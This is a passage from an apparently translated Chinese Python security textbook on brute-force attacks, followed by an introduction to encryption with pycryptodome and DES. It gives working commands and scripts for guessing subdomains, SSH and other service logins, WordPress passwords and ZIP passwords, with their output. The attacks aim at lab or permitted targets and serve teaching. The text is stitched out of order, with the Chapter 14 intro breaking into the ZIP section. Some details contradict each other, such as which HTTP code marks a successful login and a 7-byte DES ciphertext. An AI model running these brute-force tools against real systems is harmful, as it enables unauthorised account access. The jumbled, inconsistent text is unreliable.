  --verify / --no-verify Verify domain name is sane before beginning, enabled by default
  --version Show the version and exit.
  --help Show this message and exit.
```

在下面的执行中，我们获取了域名 python.org 的子域名，并将结果保存到一个 JSON 文件中：

```
$ aiodnsbrute python.org --output json
[*] Brute forcing python.org with a maximum of 512 concurrent tasks...
[*] Using local resolver to verify python.org exists.
[*] Using recursive DNS with the following servers: ['192.168.18.1']
[*] No wildcard response was detected for this domain.
[*] Using pycares 'query' function to perform lookups, CNAMEs cannot be identified
[*] Wordlist loaded, proceeding with 1000 DNS requests
[+] www.python.org ['151.101.132.223']
[+] mail.python.org ['188.166.95.178']
[+] blog.python.org ['151.101.0.175', '151.101.64.175', '151.101.128.175', '151.101.192.175']
[+] staging.python.org ['54.196.16.164', '54.91.6.89', '34.201.80.84', '54.157.4.65']
[+] legacy.python.org ['167.99.21.118', '159.89.245.108']
[+] status.python.org ['52.215.192.131']
[+] monitoring.python.org ['140.211.10.83']
[+] pl.python.org ['51.83.134.165']
[+] doc.python.org ['151.101.132.175']
[+] downloads.python.org ['151.101.132.175']
[+] console.python.org ['167.99.21.118', '159.89.245.108']
```

生成的 JSON 文件内容格式如下：

```
[{"domain": "www.python.org", "ip": ["151.101.132.223"]},
{"domain": "mail.python.org", "ip": ["188.166.95.178"]}, {"domain": "blog.python.org", "ip": ["151.101.0.175", "151.101.64.175", "151.101.128.175", "151.101.192.175"]}, {"domain": "staging.python.org", "ip": ["34.201.80.84", "54.91.6.89", "54.157.4.65", "54.196.16.164"]}, {"domain": "legacy.python.org", "ip": ["159.89.245.108", "167.99.21.118"]}, {"domain": "status.python.org", "ip": ["52.215.192.133"]}, {"domain": "monitoring.python.org", "ip": ["140.211.10.83"]}, {"domain": "pl.python.org", "ip": ["51.83.134.165"]}, {"domain": "doc.python.org", "ip": ["151.101.132.175"]}, {"domain": "downloads.python.org", "ip": ["151.101.132.175"]}, {"domain": "console.python.org", "ip": ["167.99.21.118", "159.89.245.108"]}, {"domain": "wiki.python.org", "ip": ["161.35.181.181", "159.203.120.55"]}, {"domain": "es.python.org", "ip": ["185.199.109.153", "185.199.111.153", "185.199.108.153", "185.199.110.153"]}, {"domain": "svn.python.org", "ip": ["159.89.245.108", "167.99.21.118"]}, {"domain": "docs.python.org", "ip": ["151.101.132.223"]}, {"domain": "jobs.python.org", "ip": ["167.99.21.118", "159.89.245.108"]}]
```

我们将继续分析其他工具来执行暴力破解攻击，以便连接到服务器并发现可用的服务。

## 使用 BruteSpray 进行暴力破解攻击

BruteSpray 是一个用 Python 编写的脚本，它能够使用 Nmap 端口扫描器扫描主机和开放端口。该工具会自动提供输出，以便后续使用 Medusa 程序攻击在各个主机上发现的服务。

该项目的仓库可以在 GitHub (https://github.com/x90skysn3k/brutespray) 上找到，你可以在那里找到该工具的源代码，下载并在任何 Linux 操作系统上执行。

Medusa 是一个负责执行暴力破解过程并尝试对 SSH 或 FTP 等服务进行身份验证的脚本，以及其他协议。在基于 Debian 的发行版中，可以使用以下命令安装 Medusa：

```
$ sudo apt-get install medusa
```

例如，我们可以使用 Medusa 对一个 IP 地址执行暴力破解攻击，使用用户和密码的文件字典：

```
$ medusa -h <ip_address> -U users_dictionary.txt -P passwords_dictionary.txt -M http
```

该脚本设计用于在流行的 Kali Linux 安全发行版以及所有其他基于 Debian 的发行版上运行。如果我们有一个基于 Debian 的 Linux 操作系统，安装就像执行以下操作一样简单：

```
$ apt-get install brutespray
```

如果你使用的是其他操作系统，另一个选择是从 GitHub 仓库中的源代码手动安装：

```
$ git clone https://github.com/x90skysn3k/brutespray
```

通过在终端中执行以下命令，我们将看到所有可以执行的选项：

```
$ python brutespray.py -h
usage: brutespray.py [-h] [-f FILE] [-o OUTPUT] [-s SERVICE] [-t THREADS]
                    [-T HOSTS] [-U USERLIST] [-P PASSLIST] [-C COMBO] [-u USERNAME]
                    [-p PASSWORD] [-c] [-i] [-m] [-q] [-v VERBOSE] [-w DEBUG]
Usage: python brutespray.py <OPTIONS>
optional arguments:
  -h, --help            show this help message and exit

Menu Options:
  -f FILE, --file FILE  GNMAP, JSON or XML file to parse
  -o OUTPUT, --output OUTPUT
                        Directory containing successful attempts
  -s SERVICE, --service SERVICE
                        specify service to attack
  -t THREADS, --threads THREADS
                        number of medusa threads
  -T HOSTS, --hosts HOSTS
                        number of hosts to test concurrently
  -U USERLIST, --userlist USERLIST
                        reference a custom username file
  -P PASSLIST, --passlist PASSLIST
                        reference a custom password file
  ...
```

首先，我们需要执行 Nmap 工具来发现我们正在分析的服务器中可用的主机和服务，并将此信息导出以供 BruteSpray 使用：

```
$ sudo nmap -sS -sV scanme.nmap.org -vv -n -oA nmap_output
PORT      STATE SERVICE  REASON          VERSION
22/tcp    open  ssh      syn-ack ttl 52  OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
80/tcp    open  http     syn-ack ttl 53  Apache httpd 2.4.7 ((Ubuntu))
9929/tcp  open  nping-echo syn-ack ttl 53 Nping echo
31337/tcp open  tcpwrapped syn-ack ttl 53
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

然后，我们可以通过导入 Nmap 生成的文件来执行 BruteSpray，如下所示：

```
$ python brutespray.py --file nmap_output.xml -t 5 -T 2
```

通过前面的命令，我们使用从特定服务器执行nmap命令生成的nmap_output.xml文件执行了一次暴力破解攻击。通过`-t`和`-T`选项，我们指定了并发测试的线程数和主机数。

## 使用Cerbrutus进行暴力破解攻击

Cerbrutus是一个用Python编写的模块化暴力破解工具，用于从SSH、FTP和其他网络服务进行非常快速的密码注入。该工具使用**Paramiko**模块（https://github.com/paramiko/paramiko）的自定义实现，以克服在实现SSH暴力破解时遇到的一些小问题。该工具可以从GitHub仓库中的源代码手动安装：

```
$ git clone https://github.com/Cerbrutus-BruteForcer/cerbrutus
$ python cerbrutus.py --help
usage: cerbrutus.py [-h] -U USERS -P PASSWORDS [-p PORT] [-t THREADS] [-q [QUIET [QUIET ...]]] Host Service

Python based network brute forcing tool!

positional arguments:
  Host                  The host to connect to - in IP or VHOST/Domain Name form
  Service               The service to brute force (currently implemented 'SSH')

optional arguments:
  -h, --help            show this help message and exit
  -U USERS, --users USERS
                        Either a single user, or the path to the file of users you wish to use
  -P PASSWORDS, --passwords PASSWORDS
                        Either a single password, or the path to the password list you wish to use
  -p PORT, --port PORT  The port you wish to target (only required if running on a non standard port)
  -t THREADS, --threads THREADS
                        Number of threads to use
  -q [QUIET [QUIET ...]], --quiet [QUIET [QUIET ...]]
                        Do not print banner
```

例如，我们可以使用此工具对SSH服务执行暴力破解攻击，使用wordlists/fasttrack.txt字典文件作为密码。该字典可以在GitHub仓库的URL https://github.com/Cerbrutus-BruteForcer/cerbrutus/blob/main/wordlists/fasttrack.txt 找到，包含一个用于测试与SSH服务连接的单词列表：

```
$ python cerbrutus.py scanme.nmap.org SSH -U "user" -P wordlists/fasttrack.txt -t 10
[*] - Initializing password list...
Read in 223 words from wordlists/fasttrack.txt
[+] - Running with 10 threads...
[*] - Starting attack against user@scanme.nmap.org:22
[*] - Trying: 223/223
[*] - Approaching final keyspace...
```

在本节中，我们回顾了用于执行暴力破解攻击的主要Python工具。我们将继续分析如何在Web应用程序中执行暴力破解攻击。

## 为Web应用程序执行暴力破解攻击

在本节中，我们将分析如何对网站执行字典攻击，以确定允许在网站上进行身份验证的用户名和密码。在本节中，我们将使用Docker在本地机器上部署一个WordPress环境。

## 执行WordPress站点

部署WordPress服务器（包括其数据库）最简单的方法之一是使用**Docker Compose**（https://docs.docker.com/compose），因为它简化了启动WordPress实例所需的不同服务的创建。

以下docker-compose.yml文件可以在wordpress文件夹中找到：

```
version: "3.9"
services:
  db:
    image: mysql:5.7
    volumes:
      - db_data:/var/lib/mysql
    restart: always
    environment:
      MYSQL_ROOT_PASSWORD: somewordpress
      MYSQL_DATABASE: wordpress
      MYSQL_USER: wordpress
      MYSQL_PASSWORD: wordpress
  wordpress:
    depends_on:
      - db
    image: wordpress:latest
    volumes:
      - wordpress_data:/var/www/html
    ports:
      - "8000:80"
    restart: always
    environment:
      WORDPRESS_DB_HOST: db:3306
      WORDPRESS_DB_USER: wordpress
      WORDPRESS_DB_PASSWORD: wordpress
      WORDPRESS_DB_NAME: wordpress
volumes:
  db_data: {}
  wordpress_data: {}
```

清单文件指定了MySQL 5.7和Apache分别作为我们的数据库管理器和应用服务器。

安装将在容器内的端口80上发布，并将请求重定向到我们机器上的端口8000。它还将使用安装Docker的机器上的/var/www/html文件夹来托管WordPress安装文件，以及/var/lib/mysql文件夹用于数据库。

要构建容器和我们的堆栈，请在wordpress文件夹内执行以下命令：

```
$ docker-compose up -d
```

运行前面的命令时，我们应该会看到Docker为执行WordPress服务器而创建的进程，以及存储MySQL数据库的容器：

```
$ docker ps
CONTAINER ID   IMAGE          COMMAND                  CREATED          STATUS          PORTS                  NAMES
1301bb183ae9   wordpress:latest   "docker-entrypoint.s..."   36 minutes ago   Up 35 minutes   0.0.0.0:8000->80/tcp, :::8000->80/tcp   descargas-wordpress-1
27c5455cf1ae   mysql:5.7          "docker-entrypoint.s..."   36 minutes ago   Up 36 minutes   3306/tcp, 33060/tcp
```

要访问部署在localhost上的WordPress服务器，我们可以使用以下URL：

http://localhost:8000/wp-admin/install.php

在下面的截图中，我们可以看到安装WordPress的第一步，我们在此输入有关站点的信息以及用于与此服务器进行身份验证的用户凭据。

![](img/94718076aff7986b25e38f5571b77c9e_510_0.png)

图13.3：WordPress配置

安装并配置好WordPress后，使用上一步输入的用户名和密码登录应用程序。

![](img/94718076aff7986b25e38f5571b77c9e_511_0.png)

图13.4：WordPress登录页面

接下来，我们将使用此场景创建我们自己的自动化工具，以对这个WordPress服务器安装执行暴力破解攻击。为此，我们需要从登录表单中提取用户名和密码字段的数据，对于任何WordPress安装，该表单都位于路径/wp-login.php（http://localhost:8000/wp-login.php）。

```html
<script type="text/javascript"></script>
<div id="login">
  <h1></h1>
  <form id="loginform" name="loginform" action="http://localhost:8000/wp-login.php" method="post">
    <p>
      <label for="user_login">Username or Email Address</label>
      <input id="user_login" class="input" type="text" name="log" value="" size="20" autocapitalize="none" autocomplete="username">
    </p>
    <div class="user-pass-wrap">
      <label for="user_pass">Password</label>
      <div class="wp-pwd">
        <input id="user_pass" class="input password-input" type="password" name="pwd" value="" size="20" autocomplete="current-password">
```

图13.5：WordPress登录页面

查看网站的源代码，我们可以看到用户名字段的名称是`log`，密码字段的名称是`pwd`。在我们的Python脚本中，我们将使用这些名称向登录模块发送POST请求。

在下面的示例中，我们读取dictionary_wordpress.txt文件中的每个单词，并向WordPress服务器发送包含与用户和密码相关数据的POST请求。以下脚本可以在wordpress文件夹中的wordpress_login.py文件中找到：

```python
import requests
dictionary = open("dictionary_wordpress.txt","r")
for word in dictionary.readlines():
    data = {'log':'user@domain.com','pwd':word.strip("\n")  }
    response = requests.post("http://localhost:8000/wp-login.php",
data=data, allow_redirects=False)
    if response.status_code in [301,302]:
        print("Credentials are valid:", data)
        break
    else:
        print("Credentials are wrong", data)
```

我们根据HTTP响应代码检查登录是否成功。HTTP代码对应于根据客户端进行的查询所获得的响应。

成功的登录将产生200状态码。不存在的资源将返回403或404代码，而重定向将生成301或302。

接下来，我们运行上面的脚本来测试此行为：

```
$ python wordpress_login.py
Credentials are wrong {'log': 'user@domain.com', 'pwd': 'linux'}
Credentials are wrong {'log': 'user@domain.com', 'pwd': 'admin'}
Credentials are wrong {'log': 'user@domain.com', 'pwd': 'security'}
Credentials are valid: {'log': 'user@domain.com', 'pwd': 'admin_security'}
```

我们也可以从Python解释器执行一些测试。在前两个查询中，我们可以看到它返回代码200，因为凭据不正确，而在最后执行的测试中，凭据是正确的，因为它返回代码302：

```
>>> import requests
>>> data={'log':'wordpress','pwd':'security'}
>>> response = requests.post("http://localhost:8000/wp-login.php",
data=data, allow_redirects=False)
>>> response
<Response [200]>
```

## 对ZIP文件执行暴力破解攻击

在本节中，我们将分析如何创建带密码的ZIP文件，并执行暴力字典破解过程以获取密码，从而解压ZIP文件的内容。

## 在Python中处理ZIP文件

ZIP是一种支持无损数据压缩的归档文件格式。所谓无损压缩，是指压缩算法允许从压缩数据中完美重建原始数据。因此，ZIP文件是一个包含一个或多个压缩文件的单一文件，提供了一种将大文件变小并将相关文件保持在一起的理想方式。

要创建新文件，我们可以使用`ZipFile`类的实例，并以写入模式`w`打开；要添加文件，可以使用`write()`方法。以下脚本可在`zipfile`文件夹中的`create_zip_file.py`文件中找到：

```python
import os
import zipfile
zf = zipfile.ZipFile("zipfile.zip", "w")
for dirname, subdirs, files in os.walk('files', topdown=False):
    for filename in files:
        print(filename)
        zf.write(os.path.join(dirname, filename))
zf.close()
```

我们创建了一个包含当前目录中文件的ZIP文件。

要读取现有ZIP文件中的文件名，可以使用`namelist()`方法。以下脚本可在`zipfile`文件夹中的`list_files_zip.py`文件中找到：

```python
import zipfile
zf = zipfile.ZipFile("zipfile.zip", "r")
print(zf.namelist())
zf.close()
```

获取ZIP文件中包含的文件的另一种选择是使用`infolist`方法，并通过`filename`属性获取文件名。在以下示例中，我们列出了ZIP归档中的所有文件。以下脚本可在`zipfile`文件夹中的`list_files_zip_archive.py`文件中找到：

```python
import zipfile
def list_files_in_zip(filename):
    with zipfile.ZipFile(filename) as thezip:
        for zipinfo in thezip.infolist():
            yield zipinfo.filename
for filename in list_files_in_zip("zipfile.zip"):
    print(filename)
```

要访问ZIP内容的所有元数据，我们可以使用`infolist()`和`getinfo()`方法。例如，以下脚本可在`zipfile`文件夹中的`zip_metadata.py`文件中找到：

```python
import datetime
import zipfile
zf = zipfile.ZipFile("zipfile.zip", "r")
for info in zf.infolist():
    print(info.filename)
    print("  Comment: " + str(info.comment.decode()))
    print("  Modified: " + str(datetime.datetime(*info.date_time)))
    print("  System: " + str(info.create_system) + " (0=MS-DOS OS-2, 3=Unix)")
    print("  ZIP version: " + str(info.create_version))
    print("  Compressed: " + str(info.compress_size) + " bytes")
    print("  Uncompressed: " + str(info.file_size) + " bytes")
zf.close()
```

在前面的代码中，我们读取了ZIP文件的元数据。执行上述脚本后，我们获得了ZIP文件中文件的元数据：

```
$ python zip_metadata.py
files/file.txt
  Comment:
  Modified: 2023-04-01 00:44:26
  System: 3 (0=MS-DOS OS-2, 3=Unix)
  ZIP version: 20
  Compressed: 9 bytes
  Uncompressed: 9 bytes
```

另一个有趣的操作是使用`extractall()`方法从ZIP文件中提取文件。以下脚本可在`zipfile`文件夹中的`extract_zip.py`文件中找到：

```python
import zipfile
zipfilename = "zipfile.zip"
password = None
zf = zipfile.ZipFile(zipfilename, "r")
try:
    zf.extractall(pwd=password)
except Exception as exception:
    print('Exception', exception)
zf.close()
```

在前面的代码中，我们打开并提取了ZIP中的所有文件，无需密码。

我们将继续创建受密码保护的ZIP文件。创建带密码ZIP文件的主要选项是使用`pyminizip`模块，该模块可在Python官方仓库（https://pypi.org/project/pyminizip）中找到。可以使用以下命令安装`pyminizip`模块：

```
$ pip install pyminizip
```

该模块提供了`compress(/srcfile/path.txt, file_path_prefix, /distfile/path.zip, password, int(compress_level))`方法，其参数如下：

- 源文件路径（字符串）
- 源文件前缀路径（字符串）或None（要添加到文件的路径）
- 目标文件路径（字符串）
- 密码（字符串）或None（用于创建无密码zip）
- 压缩级别（整数），范围1到9，1（更快）<--> 9（压缩率更高）或0（默认）

在以下示例中，我们使用`compress()`方法创建了一个名为`output.zip`的ZIP文件。以下代码可在`zipfile`文件夹中的`create_zip_file_with_password.py`文件中找到：

```python
import pyminizip
input = "files/file.txt"
output = "output.zip"
password = "my_password"
compresion_level = 5
pyminizip.compress(input, None, output, password, compresion_level)
```

接下来，我们可以尝试使用压缩时使用的相同密码来解压此压缩文件的内容。以下代码可在`zipfile`文件夹中的`open_zip_file_with_password.py`文件中找到：

```python
import zipfile
filename = 'output.zip'
password = 'my_password'
my_file = zipfile.ZipFile(filename)
try:
    my_file.extractall(pwd=bytes(password, 'utf-8'))
    print(my_file)
except Exception as exception:
    print("Exception", exception)
```

执行前面的脚本时，我们可以看到它如何从ZIP文件中提取文件。如果我们尝试使用错误的密码解压，它会返回`Exception Bad password for the file 'file.txt'`：

```
$ python open_zip_file_with_password.py
<zipfile.ZipFile filename='output.zip' mode='r'>
$ python open_zip_file_with_password.py
Exception Bad password for file 'file.txt'
```

我们将继续开发一个Python脚本，该脚本读取一个压缩的zip密码文件和一个包含密码字典的文件，执行暴力破解过程，检查字典中的所有密码。如果其中一个密码正确，脚本将验证并显示它。

## 对受密码保护的ZIP文件执行暴力破解攻击

暴力破解攻击的有效性取决于所使用的字典。暴力破解字典中发现的许多密码都是简短、简单的单词或易于猜测的密码的简单排列组合。创建不易猜测的唯一密码非常重要。数字、字母和没有特殊意义的特殊字符的组合是理想的。

以下Python脚本允许我们通过暴力破解过程从ZIP文件中获取密码。以下代码可在`zipfile`文件夹中的`get_password_zip_file.py`文件中找到：

```python
import zipfile
filename = 'output.zip'
dictionary = 'password_list.txt'
my_file = zipfile.ZipFile(filename)
with open(dictionary, 'r') as f:
    for line in f.readlines():
        password = line.strip('\n')
        try:
            my_file.extractall(pwd=bytes(password,'utf-8'))
            print('Password found: %s' % password)
        except Exception as exception:
            print("Trying password:%s Exception:%s" %
(password,exception))
```

执行前面的脚本时，我们可以看到它如何尝试使用字典文件中的每个密码来解压ZIP文件的内容。如果我们尝试使用错误的密码解压，它会返回`Exception Bad password for file 'file.txt'`：

```
$ python get_password_zip_file.py
Trying password:python Exception:Bad password for file 'file.txt'
Trying password:security Exception:Bad password for file 'file.txt'
```

## 14 密码学与代码混淆

Python不仅是计算机安全领域最常用的语言之一，也因其对密码学的良好支持而闻名。本章的主要目标是介绍加密和解密信息最重要的算法，涵盖密码学函数及其在Python中的实现。

尽管本章对密码学算法进行了简要介绍，但我们假设读者具备密码学的基础知识。如果您希望了解更多，可以利用其他资源，例如 https://www.crypto101.io。

本章涵盖了Python中用于加密和解密信息的主要模块，包括 `pycryptodome` 和 `cryptography`。同时，我们将介绍使用 `secrets` 和 `hashlib` 模块安全生成密钥的Python模块。最后，我们将介绍用于**代码混淆**的Python工具。

您将掌握使用Python模块以及其他技术（如将信息隐藏在图像中的隐写术）来加密和解密信息的相关技能。

本章将涵盖以下主题：

- 密码学简介
- 使用 PyCryptodome 加密和解密信息
- 使用 cryptography 加密和解密信息
- 使用 secrets 和 hashlib 模块安全生成密钥
- 用于代码混淆的 Python 工具

## 技术要求

在开始阅读本章之前，您应该了解Python编程的基础知识，并具备一些HTTP基础知识。我们将使用Python 3.10版本，可从 www.python.org/downloads 获取。

本章的示例和源代码可在GitHub仓库中找到：https://github.com/PacktPublishing/Python-for-Security-and-Networking。

请查看以下视频以了解代码的实际运行效果：https://packt.link/Chapter14。

## 密码学简介

**密码学**是数学的一个分支，负责保障通信双方之间的信息交换安全，包括消息完整性检查、发送方/接收方身份认证和数字签名等技术。它直接支持CIA三元组（信息安全的核心模型）中的机密性要素。

以下是四种常见的密码学算法：

- **哈希函数：** 也称为单向加密，哈希函数为纯文本输入输出固定长度的哈希值，理论上无法恢复纯文本的长度或内容。单向加密函数通常用于网站中以无法检索的方式存储密码。从哈希码获取输入数据的唯一方法是通过暴力搜索可能的输入或使用匹配哈希值的表格。
- **带密钥的哈希函数：** 用于构建**消息认证码（MAC）**，旨在防止暴力攻击。
- **对称密码学：** 用于使用相同密钥加密和解密信息的系统。
- **非对称密码学：** 非对称密码学是密码学的一个分支，其中密钥被分为两部分：公钥和私钥。公钥可以自由分发，而私钥必须保密。使用此类算法的一个例子是数字签名，用于保证客户端和服务器之间交换的数据未被篡改。此类加密算法的一个例子是 **RSA**，它在SSL/TLS握手过程中用于执行密钥交换。

我们可以通过允许用户通过参数输入ZIP文件和密码字典来改进前面的脚本。在下面的示例中，我们将创建以下两个方法：

- **extract_file(zip_file, password)** 允许我们使用作为参数传递的密码提取ZIP文件的内容。如果密码不正确，将引发相关异常。如果密码正确，它将提取文件的内容。
- **main(zip_file, dictionary)** 是主方法，允许我们读取字典文件并测试其中找到的每个单词，为每个单词创建一个线程进行测试。

以下代码可以在zipfile文件夹中的zip_brute_force_dictionary.py文件中找到：

```python
import zipfile
import optparse
from threading import Thread

def extract_file(zip_file, password):
    try:
        print(f'[+] Trying password: {password}')
        zip_file.extractall(pwd=password.encode('utf-8'))
        print(f'[+] Found password: {password}')
    except Exception as exception:
        pass

def main(zip_file, dictionary):
    zip_file = zipfile.ZipFile(zip_file)
    with open(dictionary) as passwords_file:
        for line in passwords_file.readlines():
            password = line.strip('\n')
            thread = Thread(target=extract_file, args=(zip_file, password))
            thread.start()
```

我们的主程序包含与读取脚本参数相关的逻辑，如果参数正确，它将调用我们的主方法，并将ZIP文件和字典文件作为参数传递：

```python
if __name__ == '__main__':
    parser = optparse.OptionParser(usage='zip_crack.py --zipfile <ZIP_FILE> --dictionary <DICTIONARY_FILE>')
    parser.add_option('--zipfile', dest='zipfile', help='zip file')
    parser.add_option('--dictionary', dest='dictionary', help='dictionary file with possible passwords')
    (options, args) = parser.parse_args()
    if (options.zipfile == None) | (options.dictionary == None):
        print(parser.usage)
    else:
        main(options.zipfile, options.dictionary)
```

最初，我们可以使用 `-h` 选项查看脚本支持的参数。在这种情况下，为了使其正常运行，需要指定ZIP文件和字典文件：

```
$ python zip_brute_force_dictionary.py -h
Usage: zip_crack.py --zipfile <ZIP_FILE> --dictionary <DICTIONARY_FILE>
Options:
  -h, --help            show this help message and exit
  --zipfile=ZIPFILE     zip file
  --dictionary=DICTIONARY dictionary file with possible passwords
```

如果我们将ZIP文件和字典作为参数传递给程序，执行时，我们可以看到它如何找到解压ZIP文件内容所需的密码：

```
$ python zip_brute_force_dictionary.py --zipfile output.zip --dictionary password_list.txt
[+] Trying password: python
[+] Trying password: security
[+] Trying password: linux
[+] Trying password: my_password
[+] Found password: my_password
```

在本节中，我们学习了zipfile模块如何工作以提取文件内容并执行暴力攻击，使用包含可能密码的字典来打开受密码保护的ZIP文件。

## 总结

本章的目标之一是学习允许我们生成可用于执行暴力攻击以从服务器、网站和ZIP文件获取信息的模块和工具。

在下一章中，我们将探索编程包和Python模块，以使用 `pycryptodome` 和 `cryptography` 等模块实现密码学。同时，我们将介绍一些使用 `secrets` 和 `hashlib` 模块安全生成密钥的Python模块。最后，我们将介绍用于代码混淆的Python工具。

## 问题

在结束本章之际，这里列出了一些问题，供您测试对本章材料的掌握程度。您可以在*附录*的*评估*部分找到答案：

1. 使用 pydictor，我们可以执行什么命令来生成通过抓取过程从网站获取的单词字典？
2. 使用 psudohash，我们可以执行什么命令来生成包含我们感兴趣的关键字组合的单词字典？
3. 哪个用Python编写的脚本能够使用Nmap端口扫描器提供的输出执行暴力攻击？
4. 使用 Cerbrutus，我们可以执行什么命令来对SSH服务执行暴力攻击，使用 wordlists/fasttrack.txt 字典文件作为密码？
5. 我们可以使用哪个Python模块来用密码保护ZIP文件，以及可以执行什么方法来创建受密码保护的ZIP文件？

## 延伸阅读

在以下链接中，您可以找到有关本章提到的工具以及本章讨论的一些模块的官方Python文档的更多信息：

- **PyDictor** (https://github.com/LandGrey/pydictor) 是一个Python脚本，提供不同的选项来自定义字典的生成。
- **psudohash** (https://github.com/t3l3machus/psudohash) 是一个密码列表生成器，用于编排暴力攻击。
- **Aiodnsbrute** (https://github.com/blark/aiodnsbrute) 是一个Python 3.5+工具，使用 `asyncio` 模块异步暴力破解域名。
- **BruteSpray** (https://github.com/x90skysn3k/brutespray) 是一个用Python编写的脚本，能够使用Nmap端口扫描器搜索主机和开放端口，并使用Medusa执行暴力攻击。
- **Medusa** (https://github.com/jmk-foofus/medusa) 是一个快速、并行、模块化的登录暴力工具。其目标是支持尽可能多的允许远程认证的服务。
- **Cerbrutus** (https://github.com/Cerbrutus-BruteForcer/cerbrutus) 是一个用Python编写的模块化暴力工具，用于从SSH、FTP和其他网络服务进行非常快速的密码注入。
- **Brut3k1t** (https://github.com/maitreyarael/brut3k1t) 是一个服务器端暴力模块，支持对各种协议进行字典攻击。当前完整支持的协议有ssh、ftp、smtp、xmpp和telnet。

## 加入我们的Discord社区

加入我们社区的Discord空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_521_0.png)

## 使用 pycryptodome 加密和解密信息

在本节中，我们将回顾加密算法以及用于加密和解密数据的 pycryptodome 模块。

## pycryptodome 简介

**PyCryptodome** (https://pypi.org/project/pycryptodome) 加密模块支持分组加密、流加密和哈希计算功能。该模块主要用 Python 编写，但出于性能考虑，部分例程使用 C 语言编写。其主要特点包括：

- 主要支持的分组密码有 HASH、**高级加密标准 (AES)**、DES、DES3、IDEA 和 RC5。
- 认证加密模式（GCM、CCM、EAX、SIV 和 OCB）。
- 椭圆曲线密码学。
- **Rivest-Shamir-Adleman (RSA)** 和 DSA 密钥生成。
- 改进且更紧凑的 API，包括用于密码的 nonce 和**初始化向量 (IV)** 属性，以随机化数据生成。Nonce 是密码学中的一个术语，指在密码操作中仅使用一次的任意数字。为确保其仅使用一次，nonce 包含时间戳，这意味着它仅在特定时间段内有效。

要在 Python 3 中使用此模块，我们需要安装以下 python3-dev 和 build-essential 包：

```
$ sudo apt-get install build-essential python3-dev
```

你可以在 Python 包索引中找到此模块，并可以使用以下命令安装：

```
$ sudo python3 -m pip install pycryptodome
```

我们可以使用 Crypto.Cipher 包来导入特定的密码类型：

```
from Crypto.Cipher import [Chiper_Type]
```

Crypto.Cipher 包包含用于保护数据机密性的算法。该包支持以下三种加密算法：

- **对称密码**：所有参与方使用相同的密钥进行解密和加密。对称密码通常非常快，可以处理大量数据。
- **非对称密码**：发送方和接收方使用不同的密钥。发送方使用公钥（非密钥）加密，而接收方使用私钥（密钥）解密。非对称密码通常非常慢，只能处理非常小的有效负载。
- **混合密码**：上述两种密码可以组合在一个结构中，继承两者的优点。非对称加密用于保护短期对称密钥，而对称加密（在该密钥下）加密实际消息。

我们可以使用 new 方法构造函数来初始化密码：

```
new ([key], [mode], [Vector IV])
```

使用此方法时，只有密钥是必需参数，我们必须考虑加密类型是否要求其具有特定大小。可能的模式有 MODE_ECB、MODE_CBC、MODE_CFB、MODE_PGP、MODE_OFB、MODE_CTR 和 MODE_OPENPGP。你可以在模块文档中找到有关这些模式的更多信息：https://pycryptodome.readthedocs.io/en/latest/src/cipher/aes.html#Crypto.Cipher.AES.new。

如果使用 MODE_CBC 或 MODE_CFB 模式，则必须初始化第三个参数（**Vector IV**），这允许密码设置初始值。某些密码可能有可选参数，例如 AES，可以通过 block_size 和 key_size 参数指定块和密钥大小。

该模块通过使用 Crypto.Hash 子模块提供对哈希函数的支持。你可以使用以下指令导入特定的哈希类型，其中 hash_type 是一个值，可以是 MD5、SHA-1 和 SHA-256 中支持的哈希函数之一：

```
Crypto.Hash import [hash_type]
```

我们可以使用 MD5 哈希函数来获取文件的校验和。你可以在 pycryptodome 文件夹内的 checksSumFile.py 文件中找到以下代码：

```
from Crypto.Hash import MD5
def get_file_checksum(filename):
    hash = MD5.new()
    chunk_size = 8191
    with open(filename, 'rb') as file:
        while True:
            chunk = file.read(chunk_size)
            if len(chunk) == 0:
                break
            hash.update(chunk)
        return hash.hexdigest()
print('The MD5 checksum is', get_file_checksum('checksSumFile.py'))
```

在前面的代码中，我们使用 MD5 哈希来获取文件的校验和。我们使用 update() 方法设置获取哈希所需的数据，最后，我们使用 hexdigest() 方法生成哈希。我们可以看到哈希是如何按块或信息片段计算的；我们使用块，因此从内存角度来看，这是一种更高效的技术。前面脚本的输出将与此处显示的类似：

```
$ python checksSumFile.py
The MD5 checksum is 477f570808d8cd31ee8b1fb83def73c4
```

我们将继续分析不同的加密算法，例如 DES 算法，其中块的长度为八个字符，当我们想用相同的加密密钥进行加密和解密时经常使用。

## 使用 DES 算法加密和解密

DES 是一种分组密码，这意味着要加密的文本是八的倍数，因此你需要在要加密的文本末尾添加空格以完成八个字符。加密 API 的操作如下：

首先通过使用以下语法从相应的密码模块调用 new() 函数来创建密码对象的实例：Crypto.Cipher.DES.new()。第一个参数是加密密钥，其长度取决于我们使用的密码。你可以传递额外的密码或模式特定参数，例如操作模式。

要加密数据，请使用明文调用加密对象的 encrypt() 方法。该方法返回密文块。或者，使用 output 参数，你可以为输出指定一个预分配的缓冲区。

要解密数据，我们使用密文调用加密对象的 decrypt() 方法。该方法返回明文片段。

以下脚本加密用户和消息，模拟服务器接收凭据，然后显示解密后的数据。你可以在 pycryptodome 文件夹内的 DES_encrypt_decrypt.py 文件中找到以下代码：

```
from Crypto.Cipher import DES
# Fill with spaces the user until 8 characters
user = "user      ".encode("utf8")
message = "message ".encode("utf8")
key='mycipher'
# we create the cipher with DES
cipher = DES.new(key.encode("utf8"),DES.MODE_ECB)
# encrypt username and message
cipher_user = cipher.encrypt(user)
cipher_message = cipher.encrypt(message)
print("Cipher User: " + str(cipher_user))
print("Cipher message: " + str(cipher_message))
# We simulate the server where the messages arrive encrypted
cipher = DES.new(key.encode("utf8"),DES.MODE_ECB)
decipher_user = cipher.decrypt(cipher_user)
decipher_message = cipher.decrypt(cipher_message)
print("Decipher user: " + str(decipher_user.decode()))
print("Decipher Message: " + str(decipher_message.decode()))
```

前面的脚本使用 DES 加密数据，因此它首先做的是导入 DES 模块并创建一个密码对象，其中 mycipher 参数值是加密密钥。

需要注意的是，加密和解密密钥必须具有相同的值。在我们的示例中，我们在 encrypt 和 decrypt 方法中都使用了 key 变量。这将是前面脚本的输出：

```
$ python DES_encrypt_decrypt.py
Cipher User: b'\xcc0\xce\x11\x02\x80\xdb&'
Cipher message: b'}\x93\xcb\x14\xde\x17\x8b'
Decipher user: user
Decipher Message: message
```

